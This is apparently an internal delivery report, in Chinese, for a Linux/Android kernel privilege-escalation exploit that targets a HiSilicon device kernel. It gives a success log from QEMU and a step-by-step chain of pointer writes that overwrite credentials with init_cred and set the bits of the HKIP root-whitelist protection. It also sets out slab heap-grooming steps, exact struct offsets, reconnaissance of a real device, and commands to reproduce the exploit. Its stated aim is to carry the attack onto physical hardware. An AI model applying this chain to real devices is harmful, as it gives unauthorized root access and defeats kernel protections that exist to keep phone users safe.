# 交付说明：已交付什么、缺什么、证据在哪

> 状态时间：2026-12-12。源码根 `build/Code_opensource/kernel/`（见 `../README.md` §一）。

---

## 一、已交付：QEMU 上的完整无特权提权（无 `shrink`、无 fake fops、无间接调用）

**证据日志：`work/logs/gl-cred-r35.log`、`gl-cred-r36.log`、`gl-cred-r37.log`
（调整释放顺序后连续三次一次成功）**

```
[leak] S=… slot=… ; tight spray xattr=256
[gl] write1 (read mm->owner) rc=0
[gl] hkip bit:     bits=0xffffff907980c000 pid=207 write@0xffffff907980c014 rc=0
[gl] hkip gid bit: bits=0xffffff907980b000 rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[proof] open /tmp/proof-uid0.txt -> 3 errno=0
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[gl] child status: Uid:	0	0	4294967254	0
```

链条（每一步都只用 `rb_erase` 的指针写）：

| # | 写什么 | 值 | 为什么 |
|---|---|---|---|
| 1 | `&random_table[5].data` | `mm_live + 0x318` | `proc_do_uuid()` 会把该指针处的 16 字节格式化成 `boot_id`，于是读回 `mm->owner`（活子进程的 `task_struct`） |
| 2 | `hkip_uid_root_bits + pid/8 - 5` | 一个内核指针 | 该数组是页对齐 `.bss`；`hkip_get_bit()` 就是 `bits[pos/8]>>(pos%8)`；内核指针第 5 字节恒 `0xff`，所以放在目标位下方 5 字节必然置上本 pid 的位 |
| 3 | `hkip_gid_root_bits + pid/8 - 5` | 同上 | `hkip_check_xid_root()` 先查 UID 再查 GID |
| 4 | `task + 0x8a0`（`real_cred`） | `init_cred` | |
| 5 | `task + 0x8a8`（`cred`） | `init_cred` | |

**为什么需要第 2、3 笔**：`hkip_check_uid_root()` 在 uid 为 0 时
`force_sig(SIGKILL)`（`drivers/hisi/hhee/hkip/critdata.c:57-77`），GID 同理；
而它的第一句 `hkip_get_current_bit(bits, true)` 就是"本任务是否被允许是 root"的
白名单位。实测 `gl-cred-r30`（不置位）与 `gl-cred-r33`（只置 UID 位）都被杀。

**groom（`gl-cred-r*` 全程无 `shrink`）**：目标 slab 由我们自己的对象在
groom CPU 上冻结 → 预填 13 次 push → 1 次 push 触发 `unfreeze_partials()` →
目标页进节点 partial 链 → 收掉 `pre`/`boundary`/`post` 让它变空 →
`discard_slab()` 释放 32 KiB → 用 32700 字节的 xattr（`kmalloc_large` →
`alloc_pages(order=3)`）把它抢回来，内容即假锁/假 waiter。

**要求 (c)**：全链只写数据指针，没有 `file_operations`、没有间接调用，
因此与 `CONFIG_CFI_CLANG` 无关。

---

## 二、偏移来源

| 项 | 值 | 来源 |
|---|---|---|
| `task->real_cred` / `cred` | `0x8a0` / `0x8a8` | `pahole build/kout-arm64/vmlinux`（本机构建，结构布局由头文件与配置决定，与 LTO/CFI 无关） |
| `mm->owner` | `0x318` | 同上 |
| `mm_struct` 步长 / 每 slab 对象 | 896 / 36 | 源码推算 + 真机 `/sys/kernel/slab/mm_struct -> :A-0000896` 印证 |
| `cpu_partial` / `min_partial` | 13 / 5 | `mm/slub.c:3771-3801`、`:3762-3768`、`:3982` |
| 载体深度 | `stack+0x3870`、waiter `stack+0x3bf0` | guest 内实测（`geo3-r1.txt`、`geo4-r1.txt`） |
| 静态符号 | `random_table`、`empty_zero_page`、`init_cred`、`hkip_*_root_bits` | QEMU 的 `/proc/kallsyms` |

---

## 三、真机上已完成的只读实测

| 项 | 结果 |
|---|---|
| 设备 | `192.168.1.4:5555`，`uid=2000(shell)`、`SELinux Enforcing`、`CapEff=0`、`CapBnd=0xc0` |
| 内核 | `4.14.116 #1 SMP PREEMPT Wed Jan 24 2024`，Android clang 9.0.3 (r353983c) |
| `CONFIG_CFI` | 有（`/proc/config.gz`，命中 5 处） |
| 载体 | **`ioctl(/dev/hwlog_exception, 0xad01, 1288B)` 返回 0**（SELinux 按 `ioctlcmd` 逐条放行） |
| `mm_struct` 别名 | `/sys/kernel/slab/mm_struct -> :A-0000896` |
| `/dev/hwlog_exception` | `crw-rw--w- root:log`，shell 在 `log` 组：可写、读路径也允许（`r_all`），但设备空闲时无条目 |

---

## 四、未交付：(b) 在真机上没有可用的内核地址来源

实测被拒（`Permission denied` / `EPERM`）：

```
/proc/kallsyms              /proc/sys/kernel/kptr_restrict   /proc/cmdline
/proc/iomem                 /proc/timer_list                /proc/sched_debug
/proc/vmallocinfo           /proc/self/stack                dmesg
/proc/slabinfo              /sys/kernel/slab/mm_struct/*     fdleak ioctl(0xAC01-03)
```

`/proc/modules` 地址列全 0；`/proc/self/stat` 的 `kstkeip/kstkesp` 为 0；
`/dev/*LOG` 节点 root/system 专用；`cat /dev/hwlog_exception` 为空（只收打开之后的条目）。

⇒ 现有链的第一笔写（`&random_table[5].data`）在真机上**没有落点**。
要闭合需要其中之一：设备内核的 `Image`/`System.map`（拿链接时偏移），
或用 clang 9 + LTO + CFI 复现构建；二者都还没有。

已按问题单规范写好 `外援/f.md`（14 问，四个方向：`%p` 的真实输出、
hwlogger 条目可见性、`fs/proc` 里把内核指针交给 `%p` 的调用点、erecovery 读回长度），
等答复。

---

## 五、复现

```bash
# 文档/源码树自检
bash scripts/check-docs.sh

# QEMU 全链（每次约 20~25 分钟；写阶段依赖 spray 命中，约 2/3）
TIMEOUT=1200 bash scripts/run-exploit.sh exploit/build/ghostlock-cred gl-cred-rN 1200 \
     0xffffffc000000000,0xffffffc080000000
grep -a "PROOF:" work/logs/gl-cred-rN.log
```
